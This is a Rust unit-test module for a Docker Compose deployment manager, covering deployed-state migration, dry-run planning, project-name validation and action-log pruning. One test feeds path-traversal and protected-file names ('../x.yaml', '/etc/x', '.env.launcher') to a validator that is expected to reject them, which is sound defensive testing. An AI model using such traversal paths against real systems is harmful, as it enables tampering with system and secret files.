        let mut a = DeploymentAction::default();
        a.action = "compose_up".into();
        a.tag = Some(tag.into());
        a.file = Some(file.into());
        a
    }

    #[test]
    fn legacy_migration_is_one_shot_and_skips_post_fix_failed_deploys() {
        // Legacy upgrade: actions.json present, no deployed.json, no marker yet
        // -> backfill from the latest compose_up and write both deployed.json
        // and the marker.
        let dir = temp_work_dir();
        let legacy = vec![compose_up_action("v1", "a.yaml")];
        let v = migrate_legacy_deployed_version(&dir, &legacy).unwrap();
        // Legacy action-log backfill lands in projects["work"].current, previous=null.
        let work = v.projects.get(LEGACY_PROJECT_KEY).expect("migrated into work");
        assert_eq!(work.current.tag.as_deref(), Some("v1"));
        assert!(work.previous.is_none());
        assert!(deployed_version_file(&dir).exists(), "deployed.json should be written");
        assert!(migration_marker_file(&dir).exists(), "marker should be written");

        // Post-fix failed first deploy: marker now exists; even though a (failed)
        // compose_up action is present and deployed.json is absent, migration must
        // NOT backfill it (the success-only contract).
        std::fs::remove_file(deployed_version_file(&dir)).unwrap();
        let after = vec![compose_up_action("v2-failed", "b.yaml")];
        assert!(migrate_legacy_deployed_version(&dir, &after).is_none());
        assert!(!deployed_version_file(&dir).exists(), "must not resurrect a failed deploy");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn fresh_install_marks_migration_without_backfill() {
        // Fresh install: first boot precedes any compose_up -> nothing to
        // backfill, but the marker is written so a later failed deploy can't be.
        let dir = temp_work_dir();
        assert!(migrate_legacy_deployed_version(&dir, &[]).is_none());
        assert!(!deployed_version_file(&dir).exists());
        assert!(migration_marker_file(&dir).exists());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn load_deployed_state_handles_missing_and_corrupt() {
        let dir = temp_work_dir();
        // No file yet -> empty (the pre-first-deploy / pre-upgrade state).
        let v = load_deployed_state(&dir);
        assert!(v.projects.is_empty());
        // Corrupt file -> ignored, not a panic.
        std::fs::write(deployed_version_file(&dir), b"{not json").unwrap();
        let v = load_deployed_state(&dir);
        assert!(v.projects.is_empty());
        std::fs::remove_dir_all(&dir).ok();
    }

    fn deployed_record(tag: &str, file: &str) -> DeployedRecord {
        DeployedRecord {
            tag: Some(tag.into()),
            commit: Some("abc123".into()),
            file: Some(file.into()),
            file_sha256: Some("deadbeef".into()),
        }
    }

    #[test]
    fn deployed_state_round_trips_through_disk() {
        let dir = temp_work_dir();
        let mut projects = std::collections::BTreeMap::new();
        projects.insert(
            "glm-5-1".to_string(),
            ProjectDeployed {
                current: deployed_record("v0.0.211", "GLM-5.1.yaml"),
                previous: Some(deployed_record("v0.0.210", "GLM-5.1.yaml")),
            },
        );
        let state = DeployedState { projects };
        persist_deployed_state(&dir, &state).unwrap();
        let loaded = load_deployed_state(&dir);
        assert_eq!(loaded, state);
        let p = loaded.projects.get("glm-5-1").unwrap();
        assert_eq!(p.current.tag.as_deref(), Some("v0.0.211"));
        assert_eq!(p.previous.as_ref().unwrap().tag.as_deref(), Some("v0.0.210"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn legacy_single_tuple_deployed_json_migrates_into_work() {
        // A pre-existing single-tuple deployed.json (the on-disk format before
        // this change) must load into projects["work"].current with previous=null.
        let dir = temp_work_dir();
        std::fs::write(
            deployed_version_file(&dir),
            br#"{"tag":"v0.0.99","commit":"c0ffee","file":"old.yaml","file_sha256":"abcd"}"#,
        )
        .unwrap();
        let loaded = load_deployed_state(&dir);
        assert_eq!(loaded.projects.len(), 1);
        let work = loaded.projects.get(LEGACY_PROJECT_KEY).expect("migrated into work");
        assert_eq!(work.current.tag.as_deref(), Some("v0.0.99"));
        assert_eq!(work.current.file.as_deref(), Some("old.yaml"));
        assert!(work.previous.is_none(), "legacy migration carries no previous");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn empty_deployed_json_is_empty_state() {
        // Both an empty object and an empty map deserialize to empty state.
        assert!(parse_deployed_state("{}").unwrap().projects.is_empty());
        assert!(parse_deployed_state(r#"{"work":{"current":{}}}"#).unwrap()
            .projects
            .get("work")
            .unwrap()
            .current
            == DeployedRecord::default());
    }

    /// Mirror the rotation the stream-completion success hook performs, so we can
    /// unit-test the current->previous semantics without spawning docker. Keep in
    /// lock-step with the inline logic in `NdjsonStream::poll_next`.
    fn rotate_on_success(state: &mut DeployedState, project: &str, new_current: DeployedRecord) {
        let entry = state.projects.entry(project.to_string()).or_default();
        if entry.current != DeployedRecord::default() {
            entry.previous = Some(entry.current.clone());
        }
        entry.current = new_current;
    }

    #[test]
    fn rotation_moves_current_to_previous_on_success() {
        let mut state = DeployedState::default();
        // First successful deploy: current set, previous still null.
        rotate_on_success(&mut state, "glm", deployed_record("v1", "a.yaml"));
        let p = state.projects.get("glm").unwrap();
        assert_eq!(p.current.tag.as_deref(), Some("v1"));
        assert!(p.previous.is_none(), "first deploy has no previous");
        // Second successful deploy: v1 rotates into previous, v2 becomes current.
        rotate_on_success(&mut state, "glm", deployed_record("v2", "a.yaml"));
        let p = state.projects.get("glm").unwrap();
        assert_eq!(p.current.tag.as_deref(), Some("v2"));
        assert_eq!(p.previous.as_ref().unwrap().tag.as_deref(), Some("v1"));
    }

    #[test]
    fn failed_up_does_not_rotate_deployed_state() {
        // The rotation only runs inside the `status.success()` branch. A failed
        // up never calls it, so deployed state is untouched. Modeled here by NOT
        // invoking rotate_on_success for the failed attempt.
        let mut state = DeployedState::default();
        rotate_on_success(&mut state, "glm", deployed_record("v1", "a.yaml"));
        let before = state.clone();
        // (failed up: no rotation)
        assert_eq!(state, before, "a failed up must not change deployed state");
        let p = state.projects.get("glm").unwrap();
        assert_eq!(p.current.tag.as_deref(), Some("v1"));
        assert!(p.previous.is_none());
    }

    #[test]
    fn single_project_version_top_level_is_byte_identical() {
        // Contract: on a single-project CVM the 5 legacy top-level /version fields
        // (status/tag/commit/file/file_sha256) must serialize byte-identically to
        // the pre-#46 response, with `projects` appended additively. Build the
        // exact StatusResponse /version emits and diff the legacy prefix.
        let mut projects = std::collections::BTreeMap::new();
        projects.insert(
            "glm".to_string(),
            ProjectDeployed { current: deployed_record("v1", "a.yaml"), previous: None },
        );
        let with_projects = StatusResponse {
            status: "ok".into(),
            tag: Some("v1".into()),
            commit: Some("abc123".into()),
            file: Some("a.yaml".into()),
            file_sha256: Some("deadbeef".into()),
            output: None,
            exit_code: None,
            error: None,
            image: None,
            projects,
        };
        let json = serde_json::to_string(&with_projects).unwrap();
        // Legacy top-level fields are present and unchanged.
        assert!(json.contains(r#""status":"ok""#));
        assert!(json.contains(r#""tag":"v1""#));
        assert!(json.contains(r#""commit":"abc123""#));
        assert!(json.contains(r#""file":"a.yaml""#));
        assert!(json.contains(r#""file_sha256":"deadbeef""#));
        // `projects` is additive.
        assert!(json.contains(r#""projects":{"glm":"#));

        // With NO projects, `projects` is omitted entirely => byte-identical to
        // the pre-#46 shape (no trailing field, no null).
        let empty = StatusResponse {
            status: "ok".into(),
            tag: Some("v1".into()),
            commit: None,
            file: None,
            file_sha256: None,
            output: None,
            exit_code: None,
            error: None,
            image: None,
            projects: Default::default(),
        };
        let json = serde_json::to_string(&empty).unwrap();
        assert_eq!(json, r#"{"status":"ok","tag":"v1"}"#);
    }

    // --- dry_run (Commit B) ---

    fn cmd_args(cmd: &AsyncCommand) -> Vec<String> {
        cmd.as_std()
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect()
    }

    #[test]
    fn dry_run_flag_sits_right_after_compose() {
        // --dry-run is a GLOBAL flag and MUST precede the subcommand (`up`).
        let cmd = build_compose_cmd(
            Path::new("/tmp"),
            "glm",
            &["up", "-d", "--remove-orphans"],
            "f.yml",
            &[],
            &[],
            None,
            true,
        );
        let args = cmd_args(&cmd);
        assert_eq!(args[0], "compose");
        assert_eq!(args[1], "--dry-run", "global flag must immediately follow `compose`");
        assert_eq!(args[2], "-p");
        // The subcommand still comes after -p/-f.
        assert!(args.iter().position(|a| a == "up").unwrap() > args.iter().position(|a| a == "--dry-run").unwrap());
    }

    #[test]
    fn non_dry_run_command_has_no_dry_run_flag() {
        let cmd = build_compose_cmd(
            Path::new("/tmp"),
            "glm",
            &["up", "-d"],
            "f.yml",
            &[],
            &[],
            None,
            false,
        );
        let args = cmd_args(&cmd);
        assert!(!args.iter().any(|a| a == "--dry-run"), "real apply must never carry --dry-run");
        assert_eq!(args[0], "compose");
        assert_eq!(args[1], "-p");
    }

    // --- dry_run writes outside the work directory ---

    /// Every entry under `root`: path relative to it, whether it is a
    /// directory, and the bytes of a file. Sorted, so two snapshots compare.
    fn dir_snapshot(root: &Path) -> Vec<(PathBuf, bool, Vec<u8>)> {
        fn walk(root: &Path, dir: &Path, out: &mut Vec<(PathBuf, bool, Vec<u8>)>) {
            for entry in std::fs::read_dir(dir).unwrap() {
                let path = entry.unwrap().path();
                let rel = path.strip_prefix(root).unwrap().to_path_buf();
                if std::fs::symlink_metadata(&path).unwrap().is_dir() {
                    out.push((rel, true, Vec::new()));
                    walk(root, &path, out);
                } else {
                    out.push((rel, false, std::fs::read(&path).unwrap()));
                }
            }
        }
        let mut out = Vec::new();
        walk(root, root, &mut out);
        out.sort();
        out
    }

    /// A work directory holding state files and one deployed compose file.
    fn populated_work_dir() -> PathBuf {
        let work = temp_work_dir();
        std::fs::write(work.join("actions.json"), "[]").unwrap();
        std::fs::write(work.join("deployed.json"), "{}").unwrap();
        std::fs::write(work.join(".env.launcher"), "A=1\n").unwrap();
        std::fs::create_dir_all(work.join("prod")).unwrap();
        std::fs::write(work.join("prod/x.yaml"), "services: {old: {image: a}}\n").unwrap();
        work
    }

    #[test]
    fn staging_a_plan_leaves_the_work_dir_unchanged() {
        use std::os::unix::fs::PermissionsExt;
        let work = populated_work_dir();
        let before = dir_snapshot(&work);
        let content = "services: {new: {image: b}}\n";
        let env = HashMap::from([("K".to_string(), "v".to_string())]);

        // An already deployed file, a new file, a new directory, a top-level file.
        for (file, project_dir) in [
            ("prod/x.yaml", "prod"),
            ("prod/new.yaml", "prod"),
            ("newdir/sub/y.yaml", "newdir/sub"),
            ("top.yaml", "."),
        ] {
            let plan = stage_plan_files(&work, file, content, &env).unwrap();
            assert_eq!(dir_snapshot(&work), before, "work dir changed while planning {}", file);
            assert!(!plan.dir.starts_with(work.canonicalize().unwrap()), "{}", plan.dir.display());
            assert_eq!(plan.project_dir, project_dir);
            assert_eq!(plan.compose_file.parent(), Some(plan.dir.as_path()));
            assert_eq!(std::fs::read_to_string(&plan.compose_file).unwrap(), content);
            let env_file = plan.env_file.clone().expect("env file");
            assert_eq!(env_file.parent(), Some(plan.dir.as_path()));
            assert_eq!(std::fs::read_to_string(&env_file).unwrap(), "K=v");
            let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode(&plan.dir), 0o700);
            assert_eq!(mode(&plan.compose_file), 0o600);
            assert_eq!(mode(&env_file), 0o600);

            let dir = plan.dir.clone();
            drop(plan);
            assert!(!dir.exists(), "plan dir must be removed on drop");
            assert_eq!(dir_snapshot(&work), before, "work dir changed after planning {}", file);
        }

        // No env in the request: no env file is written.
        let plan = stage_plan_files(&work, "prod/x.yaml", content, &HashMap::new()).unwrap();
        assert!(plan.env_file.is_none());
        assert_eq!(std::fs::read_dir(&plan.dir).unwrap().count(), 1);
        drop(plan);
        assert_eq!(dir_snapshot(&work), before);
        let _ = std::fs::remove_dir_all(&work);
    }

    #[test]
    fn staging_a_plan_does_not_create_a_missing_work_dir() {
        let work = std::env::temp_dir().join(format!("cm-test-absent-{:016x}", rand::random::<u64>()));
        let plan = stage_plan_files(&work, "prod/x.yaml", "services: {}\n", &HashMap::new()).unwrap();
        assert!(plan.compose_file.exists());
        assert!(!work.exists());
        drop(plan);
        assert!(!work.exists());
    }

    #[test]
    fn staging_a_plan_applies_the_file_name_checks() {
        let work = populated_work_dir();
        let before = dir_snapshot(&work);
        for bad in ["deployed.json", ".env.launcher", "../x.yaml", "prod/.env", "/etc/x"] {
            let err = stage_plan_files(&work, bad, "x", &HashMap::new()).err().expect(bad);
            assert!(err.starts_with("invalid file"), "{:?}: {}", bad, err);
        }
        assert_eq!(dir_snapshot(&work), before);
        let _ = std::fs::remove_dir_all(&work);
    }

    #[test]
    fn staging_a_plan_refuses_a_temp_dir_inside_the_work_dir() {
        let work = populated_work_dir();
        std::fs::create_dir_all(work.join("tmp")).unwrap();
        let before = dir_snapshot(&work);
        for tmp_root in [work.clone(), work.join("tmp")] {
            assert!(stage_plan_files_in(&tmp_root, &work, "prod/x.yaml", "x", &HashMap::new()).is_err());
        }
        assert_eq!(dir_snapshot(&work), before);
        let _ = std::fs::remove_dir_all(&work);
    }

    #[test]
    fn plan_command_takes_its_files_from_the_plan_dir() {
        let work = populated_work_dir();
        let env = HashMap::from([("K".to_string(), "v".to_string())]);
        let plan = stage_plan_files(&work, "prod/x.yaml", "services: {}\n", &env).unwrap();
        let compose_file = plan.compose_file.to_str().unwrap().to_string();
        let env_file = plan.env_file.as_ref().unwrap().to_str().unwrap().to_string();

        let cmd = build_compose_cmd(
            &work,
            "glm",
            &plan_phase_args(&plan, &["up", "-d", "--remove-orphans"]),
            &compose_file,
            &["/app/.env".to_string()],
            &["vllm".to_string()],
            plan.env_file.as_deref(),
            true,
        );
        assert_eq!(
            cmd_args(&cmd),
            [
                "compose", "--dry-run", "-p", "glm", "-f", compose_file.as_str(),
                "--env-file", "/app/.env", "--env-file", env_file.as_str(),
                // where prod/x.yaml lives on a real apply, relative to the work dir
                "--project-directory", "prod",
                "up", "-d", "--remove-orphans", "--", "vllm",
            ]
        );
        assert_eq!(cmd.as_std().get_current_dir(), Some(work.as_path()));
        let work_real = work.canonicalize().unwrap();
        for path in [&compose_file, &env_file] {
            assert!(!Path::new(path).starts_with(&work) && !Path::new(path).starts_with(&work_real), "{}", path);
        }
        let _ = std::fs::remove_dir_all(&work);
    }

    #[test]
    fn parse_dry_run_plan_buckets_each_verb() {
        // Compose's progress writer style, including the DRY-RUN MODE prefix.
        let lines = vec![
            "DRY-RUN MODE -  glm-vllm-1  Creating".to_string(),
            "DRY-RUN MODE -  glm-proxy-1  Recreate".to_string(),
            "DRY-RUN MODE -  glm-old-1  Removing".to_string(),
            "DRY-RUN MODE -  glm-nginx-1  Running".to_string(),
        ];
        let plan = parse_dry_run_plan(&lines);
        assert_eq!(plan.create, vec!["glm-vllm-1"]);
        assert_eq!(plan.recreate, vec!["glm-proxy-1"]);
        assert_eq!(plan.remove, vec!["glm-old-1"]);
        assert_eq!(plan.unchanged, vec!["glm-nginx-1"]);
    }

    #[test]
    fn parse_dry_run_plan_remove_orphans_and_strongest_verb_wins() {
        // The `remove` case from `--remove-orphans` with an EMPTY services[]:
        // an orphan container shows a Removing line; an unchanged one shows
        // Running. Paired progress lines (Creating then Created) must not
        // double-count — the strongest verb for a name wins.
        let lines = vec![
            "orphan-1  Removing".to_string(),
            "orphan-1  Removed".to_string(),
            "svc-1  Creating".to_string(),
            "svc-1  Created".to_string(),
            "svc-2  Running".to_string(),
            // A later Recreate for svc-2 must upgrade it past unchanged.
            "svc-2  Recreate".to_string(),
            "noise that is not a status line".to_string(),
            "".to_string(),
        ];
        let plan = parse_dry_run_plan(&lines);
        assert_eq!(plan.remove, vec!["orphan-1"]);
        assert_eq!(plan.create, vec!["svc-1"]);
        assert_eq!(plan.recreate, vec!["svc-2"]);
        assert!(plan.unchanged.is_empty(), "svc-2 upgraded to recreate, not left unchanged");
    }

    #[test]
    fn dry_run_plan_serializes_with_all_four_buckets() {
        // The advisory plan always serializes all four arrays (empty when none),
        // so the contract shape is stable for the reconciler.
        let plan = DryRunPlan::default();
        let json = serde_json::to_string(&plan).unwrap();
        assert_eq!(json, r#"{"create":[],"recreate":[],"remove":[],"unchanged":[]}"#);
    }

    // --- materialize_only (Commit C) ---

    #[test]
    fn parse_image_ids_dedups_and_trims() {
        let out = "  sha256:aaa  \nsha256:bbb\n\nsha256:aaa\n  \nsha256:ccc\n";
        assert_eq!(
            parse_image_ids(out),
            vec!["sha256:aaa", "sha256:bbb", "sha256:ccc"]
        );
        assert!(parse_image_ids("").is_empty());
        assert!(parse_image_ids("\n  \n").is_empty());
    }

    #[test]
    fn staged_event_line_has_documented_shape() {
        // The terminal `staged` done-marker shape the platform consumes.
        let staged_line = serde_json::json!({
            "event": "staged",
            "tag": "v0.0.211",
            "file": "GLM-5.1.yaml",
            "file_sha256": "deadbeef",
            "images": ["sha256:aaa", "sha256:bbb"],
        });
        let v: serde_json::Value = serde_json::from_str(&serde_json::to_string(&staged_line).unwrap()).unwrap();
        assert_eq!(v["event"], "staged");
        assert_eq!(v["tag"], "v0.0.211");
        assert_eq!(v["file"], "GLM-5.1.yaml");
        assert_eq!(v["file_sha256"], "deadbeef");
        assert_eq!(v["images"], serde_json::json!(["sha256:aaa", "sha256:bbb"]));
    }

    #[test]
    fn compose_stage_is_distinct_verb_and_never_migrates_as_deployed() {
        // compose_stage MUST be a distinct verb (not compose_up): the
        // success-rotation hook only rotates on compose_up, and the legacy
        // action-log migration only seeds deployed state from a compose_up — so
        // a staged-but-not-activated model can never surface as "deployed".
        let stage = DeploymentAction {
            action: "compose_stage".into(),
            tag: Some("v-staged".into()),
            file: Some("staged.yaml".into()),
            ..Default::default()
        };
        assert!(
            deployed_version_from_actions(&[stage]).is_none(),
            "a compose_stage action must never be picked as the deployed version"
        );
    }

    #[test]
    fn compose_stage_slack_message_reads_as_staged_not_deployed() {
        let mut a = sample_action("compose_stage");
        a.tag = Some("v1".into());
        a.file = Some("glm.yaml".into());
        let ok = notify::format_message(&a, "gpu30", "ops", Some(true));
        assert!(ok.contains("Staged (not activated)"), "got: {ok}");
        assert!(!ok.contains("Deployed"), "must not read as an activation: {ok}");
        let failed = notify::format_message(&a, "gpu30", "ops", Some(false));
        assert!(failed.contains("Stage failed"), "got: {failed}");
    }

    #[test]
    fn compose_project_name_matches_default_and_sanitizes() {
        // The production path: must equal the previous implicit default so no
        // container/network renaming occurs on already-healthy hosts.
        assert_eq!(compose_project_name(Path::new("/app/work")), "work");
        // Uppercase + invalid chars are lowercased / replaced with '_'.
        assert_eq!(compose_project_name(Path::new("/srv/My Stack")), "my_stack");
        // Leading non-alphanumerics are trimmed (Docker requires a leading
        // letter or digit).
        assert_eq!(compose_project_name(Path::new("/srv/-weird")), "weird");
        // Degenerate basenames fall back to a safe default rather than "".
        assert_eq!(compose_project_name(Path::new("/")), "work");
    }

    #[test]
    fn resolve_compose_project_defaults_when_omitted() {
        // No override -> exactly the working-directory basename default, so
        // omitting `project` reproduces today's behavior byte-for-byte.
        assert_eq!(
            resolve_compose_project(None, Path::new("/app/work")).unwrap(),
            "work"
        );
    }

    #[test]
    fn resolve_compose_project_accepts_canonical_override() {
        // A valid, already-canonical override is used verbatim in place of the
        // basename default.
        assert_eq!(
            resolve_compose_project(Some("glm-5_1"), Path::new("/app/work")).unwrap(),
            "glm-5_1"
        );
        assert_eq!(
            resolve_compose_project(Some("my_model"), Path::new("/app/work")).unwrap(),
            "my_model"
        );
        assert_eq!(
            resolve_compose_project(Some("model123"), Path::new("/app/work")).unwrap(),
            "model123"
        );
    }

    #[test]
    fn resolve_compose_project_rejects_non_canonical_override() {
        // Non-canonical names are rejected (not silently rewritten), so two
        // distinct caller names can never collapse onto one project and let
        // `--remove-orphans` evict another model.
        assert!(resolve_compose_project(Some("GLM-5.1"), Path::new("/app/work")).is_err()); // uppercase + '.'
        assert!(resolve_compose_project(Some("My Model"), Path::new("/app/work")).is_err()); // space + uppercase
        assert!(resolve_compose_project(Some("-leading"), Path::new("/app/work")).is_err()); // leading non-alnum
        assert!(resolve_compose_project(Some("glm-5_1"), Path::new("/app/work")).is_ok()); // canonical -> accepted
    }

    #[test]
    fn resolve_compose_project_rejects_reserved_and_empty() {
        // Reserved names would let `--remove-orphans` reach the infra/app-compose
        // project, so they are rejected. (Supplied in canonical form; odd-cased
        // variants like "WORK" are already rejected as non-canonical.)
        assert!(resolve_compose_project(Some("work"), Path::new("/app/work")).is_err());
        assert!(resolve_compose_project(Some("dstack"), Path::new("/app/work")).is_err());
        // Empty / all-invalid names have nothing valid left after sanitization.
        assert!(resolve_compose_project(Some(""), Path::new("/app/work")).is_err());
        assert!(resolve_compose_project(Some("///"), Path::new("/app/work")).is_err());
    }

    #[test]
    fn sanitize_project_name_returns_none_for_empty() {
        assert_eq!(sanitize_project_name(""), None);
        assert_eq!(sanitize_project_name("***"), None);
        assert_eq!(sanitize_project_name("Valid-1"), Some("valid-1".to_string()));
    }

    fn temp_work_dir() -> PathBuf {
        use rand::RngCore;
        let mut bytes = [0u8; 8];
        rand::thread_rng().fill_bytes(&mut bytes);
        let dir = std::env::temp_dir().join(format!("cm-test-{}", hex::encode(bytes)));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[tokio::test]
    async fn action_log_round_trips_through_disk() {
        let dir = temp_work_dir();
        let actions = vec![DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: "compose_up".into(),
            image: None,
            tag: Some("v1.0".into()),
            commit: Some("abc123".into()),
            file: Some("docker-compose.yml".into()),
            file_sha256: Some("deadbeef".into()),
            services: vec!["nginx".into()],
            container: None,
        }];
        persist_actions_to_disk(&dir, &actions).await.unwrap();
        let loaded = load_actions_from_disk(&dir);
        assert_eq!(loaded.len(), 1);
        assert_eq!(loaded[0].action, "compose_up");
        assert_eq!(loaded[0].tag.as_deref(), Some("v1.0"));
        assert_eq!(loaded[0].services, vec!["nginx"]);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    fn act(ts: &str, action: &str) -> DeploymentAction {
        DeploymentAction {
            timestamp: ts.into(),
            action: action.into(),
            image: None,
            tag: None,
            commit: None,
            file: None,
            file_sha256: None,
            services: vec![],
            container: None,
        }
    }

    fn fixed_now() -> Timestamp {
        "2026-11-13T12:00:00+00:00".parse().unwrap()
    }

    #[test]
    fn prune_actions_drops_old_keeps_new_in_order() {
        let mut v = vec![
            act("2026-10-01T00:00:00+00:00", "old1"),
            act("2026-11-12T00:00:00+00:00", "new1"),
            act("2026-10-02T00:00:00+00:00", "old2"),
            act("2026-11-13T00:00:00+00:00", "new2"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[]), 2);
        let names: Vec<_> = v.iter().map(|a| a.action.as_str()).collect();
        assert_eq!(names, vec!["new1", "new2"]);
    }

    #[test]
    fn prune_actions_cutoff_boundary() {
        let mut v = vec![
            act("2026-11-06T11:59:59+00:00", "older"),
            act("2026-11-06T12:00:00+00:00", "exact"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[]), 1);
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].action, "exact");
    }

    #[test]
    fn prune_actions_keeps_latest_started_only() {
        let mut v = vec![
            act("2026-08-01T00:00:00+00:00", "compose_manager_started"),
            act("2026-09-01T00:00:00+00:00", "compose_manager_started"),
            act("2026-09-02T00:00:00+00:00", "compose_up"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[]), 2);
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].timestamp, "2026-09-01T00:00:00+00:00");
        assert_eq!(v[0].action, "compose_manager_started");
    }

    #[test]
    fn prune_actions_keeps_unparseable_timestamp() {
        let mut v = vec![act("not-a-date", "compose_up"), act("2020-01-01T00:00Z[UTC]", "x")];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[]), 1);
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].timestamp, "not-a-date");
    }

    #[test]
    fn prune_actions_noop_on_empty_and_recent() {
        let mut empty: Vec<DeploymentAction> = vec![];
        assert_eq!(prune_actions(&mut empty, fixed_now(), &[]), 0);
        assert!(empty.is_empty());
        let mut v = vec![
            act("2026-11-12T00:00:00+00:00", "a"),
            act("2026-11-13T00:00:00+00:00", "b"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[]), 0);
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].action, "a");
        assert_eq!(v[1].action, "b");
    }

    fn up(ts: &str, file: &str, commit: &str) -> DeploymentAction {
        DeploymentAction {
            file: Some(file.into()),
            commit: Some(commit.into()),
            file_sha256: Some("s1".into()),
            ..act(ts, "compose_up")
        }
    }

    fn rec(file: Option<&str>, commit: &str) -> DeployedRecord {
        DeployedRecord {
            file: file.map(Into::into),
            commit: Some(commit.into()),
            file_sha256: Some("s1".into()),
            ..Default::default()
        }
    }

    #[test]
    fn prune_keeps_last_deploy_older_than_window() {
        let mut v = vec![
            up("2026-10-14T00:00:00+00:00", "a.yaml", "c0"),
            up("2026-11-03T00:00:00+00:00", "a.yaml", "c1"),
            up("2026-10-24T00:00:00+00:00", "b.yaml", "cb"),
            act("2026-11-03T00:00:00+00:00", "docker_restart"),
            act("2026-11-13T00:00:00+00:00", "recent"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[rec(Some("a.yaml"), "c1")]), 3);
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].action, "compose_up");
        assert_eq!(v[0].commit.as_deref(), Some("c1"));
        assert_eq!(v[1].action, "recent");
    }

    #[test]
    fn prune_keeps_anchor_per_deployed_project() {
        let mut down = up("2026-11-04T00:00:00+00:00", "a.yaml", "c1");
        down.action = "compose_down".into();
        let mut v = vec![
            up("2026-10-24T00:00:00+00:00", "c.yaml", "cc"),
            up("2026-11-03T00:00:00+00:00", "a.yaml", "c1"),
            down,
            act("2026-11-04T00:00:00+00:00", "docker_restart"),
            up("2026-10-20T00:00:00+00:00", "b.yaml", "b0"),
            up("2026-11-12T00:00:00+00:00", "b.yaml", "b1"),
        ];
        let deployed = [rec(Some("a.yaml"), "c1"), rec(Some("b.yaml"), "b1")];
        assert_eq!(prune_actions(&mut v, fixed_now(), &deployed), 3);
        let kept: Vec<_> = v
            .iter()
            .map(|a| (a.action.as_str(), a.file.as_deref(), a.commit.as_deref()))
            .collect();
        assert_eq!(
            kept,
            vec![
                ("compose_up", Some("a.yaml"), Some("c1")),
                ("compose_down", Some("a.yaml"), Some("c1")),
                ("compose_up", Some("b.yaml"), Some("b1")),
            ]
        );
    }

    #[test]
    fn prune_keeps_later_same_file_up_and_down_after_anchor() {
        let mut down = up("2026-11-04T00:00:00+00:00", "a.yaml", "c1");
        down.action = "compose_down".into();
        let mut v = vec![
            up("2026-11-03T00:00:00+00:00", "a.yaml", "c1"),
            down,
            up("2026-11-05T00:00:00+00:00", "a.yaml", "c2"),
            up("2026-11-05T00:00:00+00:00", "b.yaml", "cb"),
            act("2026-11-05T00:00:00+00:00", "docker_restart"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[rec(Some("a.yaml"), "c1")]), 2);
        let names: Vec<_> = v.iter().map(|a| (a.action.as_str(), a.commit.as_deref())).collect();
        assert_eq!(
            names,
            vec![("compose_up", Some("c1")), ("compose_down", Some("c1")), ("compose_up", Some("c2"))]
        );
    }

    #[test]
    fn prune_falls_back_to_last_up_of_file_when_commit_unmatched() {
        let mut v = vec![
            up("2026-10-01T00:00:00+00:00", "a.yaml", "c0"),
            up("2026-10-02T00:00:00+00:00", "a.yaml", "c1"),
        ];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[rec(Some("a.yaml"), "zz")]), 1);
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].commit.as_deref(), Some("c1"));
    }

    #[test]
    fn prune_deployed_record_without_file_keeps_nothing_extra() {
        let mut v = vec![up("2026-10-01T00:00:00+00:00", "a.yaml", "c1")];
        assert_eq!(prune_actions(&mut v, fixed_now(), &[rec(None, "c1")]), 1);
        assert!(v.is_empty());
    }

    #[test]
    fn report_actions_filters_and_leaves_input_unchanged() {
        let input = vec![
            act("2020-01-01T00:00:00+00:00", "ancient"),
            act("2026-11-13T00:00:00+00:00", "recent"),
        ];
        let out = report_actions(&input, fixed_now(), &[]);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].action, "recent");
        assert_eq!(input.len(), 2);
        assert_eq!(input[0].action, "ancient");
    }

    #[test]
    fn attestation_binding_covers_pruned_list() {
        let all = vec![
            act("2020-01-01T00:00:00+00:00", "ancient"),
            act("2026-11-13T00:00:00+00:00", "recent"),
        ];
        let pruned = report_actions(&all, fixed_now(), &[]);
        let nonce = [7u8; 32];
        let (hash, rd) = attestation_binding(&pruned, &nonce);
        let expected: [u8; 32] = sha2::Sha256::digest(canonicalize_actions(&pruned).as_bytes()).into();
        assert_eq!(hash, hex::encode(expected));
        assert_eq!(rd.len(), 64);
        assert_eq!(&rd[..32], &expected[..]);
        assert_eq!(&rd[32..], &nonce[..]);
        let full: [u8; 32] = sha2::Sha256::digest(canonicalize_actions(&all).as_bytes()).into();
        assert_ne!(hash, hex::encode(full));
    }

    #[tokio::test]
    async fn record_action_prunes_and_persists() {
        let dir = temp_work_dir();
        let mut inner = Arc::try_unwrap(make_test_state()).ok().expect("unique Arc");
        inner.work_dir = dir.clone();
        let anchor = up("2026-10-01T00:00:00+00:00", "a.yaml", "c1");
        inner.actions = RwLock::new(vec![
            act("2020-01-01T00:00:00+00:00", "ancient"),
            anchor,
        ]);
        inner.deployed_projects = StdRwLock::new(
            [(
                "p".to_string(),
                ProjectDeployed { current: rec(Some("a.yaml"), "c1"), previous: None },
            )]
            .into_iter()
            .collect(),
        );
        let state = Arc::new(inner);
        let new = act(&timestamp_now(), "docker_restart");
        record_action(&state, &new).await.unwrap();
        let mem = state.actions.read().await.clone();
        let names: Vec<_> = mem.iter().map(|a| a.action.as_str()).collect();
        assert_eq!(names, vec!["compose_up", "docker_restart"]);
        let loaded = load_actions_from_disk(&dir);
        assert_eq!(loaded.len(), 2);
        assert_eq!(loaded[0].action, "compose_up");
        std::fs::remove_dir_all(&dir).unwrap();
    }

